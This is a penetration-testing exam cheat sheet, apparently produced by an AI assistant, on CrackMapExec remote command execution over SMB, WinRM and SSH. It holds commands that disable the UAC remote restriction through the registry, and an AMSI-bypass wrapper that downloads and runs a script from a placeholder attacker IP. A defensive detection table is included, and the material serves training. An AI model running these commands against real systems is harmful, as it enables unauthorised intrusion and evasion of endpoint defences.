
---

### 📋 Part 2: The Cheat Sheet


---
tags:
  - cpts
  - penetration-testing
  - "Active Directory"
  - "Command Execution"
  - "Evasion"
date: "2026-09-05"
status: complete
difficulty: intermediate
---

# Command Execution & Evasion

> **🎯 Objective:** Execute remote commands via SMB, WinRM, and SSH, bypass UAC restrictions, and evade AMSI/AV detection using CrackMapExec.

---

## 📋 Overview

CrackMapExec supports multiple protocols and methods for remote command execution. Understanding the nuances of Windows UAC, execution fallbacks, and PowerShell obfuscation is critical for reliable post-exploitation and avoiding detection.

**Key Concepts:**
- UAC `LocalAccountTokenFilterPolicy` Restrictions
- SMB Execution Methods (`wmiexec`, `smbexec`, `atexec`, `mmcexec`)
- CMD (`-x`) vs. PowerShell (`-X`)
- Custom AMSI Bypass Workarounds
- WinRM & SSH Execution

---

## 🔍 Phase 1: Understanding UAC Restrictions

### The Local Admin Trap
By default, only the built-in Administrator (RID 500) can execute remote commands on a local account. Other local admins will authenticate successfully but **will not** get `(Pwn3d!)` or execute commands.

```bash
# This will FAIL to execute if 'localadmin' is not RID 500
cme smb <target> -u localadmin -p 'Password99!' --local-auth -x whoami
```

### The Fix: Modify Registry (Requires RID 500 Access)
```bash
# 1. Authenticate as the built-in Administrator
cme smb <target> -u Administrator -p '<password>' --local-auth -x "reg add HKLM\SOFTWARE\MICROSOFT\WINDOWS\CURRENTVERSION\POLICIES\SYSTEM /V LocalAccountTokenFilterPolicy /t REG_DWORD /d 1 /f"

# 2. Now non-RID 500 local admins can execute commands
cme smb <target> -u localadmin -p 'Password99!' --local-auth -x whoami
```
> [!SUCCESS] Domain Account Exception
> Domain accounts that are members of the local Administrators group **bypass this UAC restriction entirely** and can execute commands remotely without registry modifications.

---

## 💥 Phase 2: SMB Command Execution

### Basic Execution
```bash
# Execute CMD command (default method: wmiexec)
cme smb <target> -u <user> -p '<pass>' -x "whoami /all"

# Execute PowerShell command (includes built-in AMSI bypass & obfuscation)
cme smb <target> -u <user> -p '<pass>' -X '$PSVersionTable'
```

### Forcing Execution Methods
CME automatically falls back through: `wmiexec` → `atexec` → `smbexec` → `mmcexec`. You can force a specific method:
```bash
cme smb <target> -u <user> -p '<pass>' --exec-method smbexec -x whoami
cme smb <target> -u <user> -p '<pass>' --exec-method wmiexec -X 'Get-Process'
```

---

## 🛡️ Phase 3: Evading AMSI & AV

### Custom AMSI Bypass
```bash
# Load a custom AMSI bypass script before executing the PowerShell payload
cme smb <target> -u <user> -p '<pass>' -X '$PSVersionTable' --amsi-bypass /path/to/bypass.ps1
```

### ⚠️ The 8191 Character Limit Workaround
If the bypass script is too large, Windows will reject the command. Host the large script and use a tiny downloader wrapper.

**Step 1: Host the large script on your attack machine**
```bash
sudo python3 -m http.server 80
```

**Step 2: Create a tiny wrapper file (`amsi_wrapper.txt`)**
```text
IEX(New-Object Net.WebClient).DownloadString('http://YOUR_IP/bypass.ps1');
```
*(Note: The semicolon `;` at the end is required).*

**Step 3: Execute using the wrapper**
```bash
cme smb <target> -u <user> -p '<pass>' -X '$PSVersionTable' --amsi-bypass amsi_wrapper.txt
```

---

## 🌐 Phase 4: Alternative Protocols (WinRM & SSH)

### WinRM Execution
WinRM is often less restricted than SMB. Users in the "Remote Management Users" group can execute commands even if they are not local administrators.
```bash
# Execute CMD via WinRM (Port 5985/5986)
cme winrm <target> -u <user> -p '<pass>' -x whoami

# Execute PowerShell via WinRM
cme winrm <target> -u <user> -p '<pass>' -X 'Get-Process'

# Custom Port or SSL
cme winrm <target> -u <user> -p '<pass>' --port 5986 --ssl --ignore-ssl-cert -x whoami
```

### SSH Execution
Works on both Linux and Windows (OpenSSH for Windows).
```bash
# Execute via SSH with password
cme ssh <target> -u <user> -p '<pass>' -x 'ipconfig'

# Execute via SSH with Private Key (OpenSSH format)
# Note: If the key has NO passphrase, you MUST pass -p ""
cme ssh <target> -u <user> --key-file ~/.ssh/id_ed25519 -p "" -x 'whoami'
```

---

## 🗺️ Exam Mental Model

```text
Got Creds? -> Try SMB `-x` -> Got (Pwn3d!)? Yes: Execute. No: Is it a local non-RID500 admin? -> Yes: Log in as RID 500, change LocalAccountTokenFilterPolicy to 1. -> Still failing? -> Try WinRM or SSH. -> Need PowerShell? -> Use `-X` (auto AMSI bypass) or custom `--amsi-bypass` wrapper.
```

> [!SUCCESS] Execution Rule of Thumb
> Always try **WinRM** if SMB command execution fails due to UAC or AV blocking. WinRM is natively designed for remote management and often has more permissive default configurations for delegated users.

---

## 🛡️ Defensive Perspective

| Attack / Activity | Detection | Mitigation |
|---|---|---|
| WMI/SMBExec Execution | Sysmon Event ID 1 (Process Creation) showing `wmiprvse.exe` or `svchost.exe` spawning `cmd.exe` or `powershell.exe`. | Restrict WMI permissions. Monitor for anomalous child processes of WMI/Service Host. |
| AMSI Bypass Attempts | PowerShell Script Block Logging (Event ID 4104) showing known bypass signatures or `IEX` downloading external scripts. | Enable Constrained Language Mode (CLM). Block outbound HTTP requests from `powershell.exe`. |
| LocalAccountTokenFilterPolicy Change | Sysmon Event ID 13 (Registry Value Set) for `LocalAccountTokenFilterPolicy`. | Alert on any modification to `HKLM\SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System`. |

---

## 📚 Key Takeaways

> [!ABSTRACT] Must Remember
> 1. Local UAC blocks remote execution for non-RID 500 local admins. Change `LocalAccountTokenFilterPolicy` to `1` to fix, or use a Domain Admin account.
> 2. `-x` runs CMD; `-X` runs PowerShell (with built-in AMSI bypass/obfuscation).
> 3. CME tries execution methods in this order: `wmiexec` → `atexec` → `smbexec` → `mmcexec`.
> 4. Custom AMSI bypass scripts exceeding 8,191 characters will fail. Use a web-hosted downloader wrapper instead.
> 5. WinRM does not require local admin rights, only membership in "Remote Management Users" or explicit PSRemoting permissions.
> 6. When using SSH key authentication without a passphrase, you must explicitly provide `-p ""`.

---

## 🔗 Related Topics

- [[Post-Exploitation: Bypassing UAC]]
- [[Evasion: AMSI Bypass Techniques]]
- [[Active Directory: WinRM & PowerShell Remoting]]
- [[Impacket: wmiexec.py, smbexec.py, atexec.py]]

---

## 🧪 Practice

- [ ] Attempt to execute a command as a non-RID 500 local admin and observe the failure.
- [ ] Use the built-in `Administrator` account to change `LocalAccountTokenFilterPolicy` to `1`, then verify the non-RID 500 account can now execute commands.
- [ ] Host a custom AMSI bypass script on a Python web server and execute it via CME using the `--amsi-bypass` wrapper trick.
- [ ] Practice executing commands via WinRM and SSH (using both password and private key methods).
```

Let me know if you are ready to move on to the final section on **Extracting Credentials** (SAM, LSA, NTDS, LSASS), or if you have any questions about the UAC/AMSI concepts!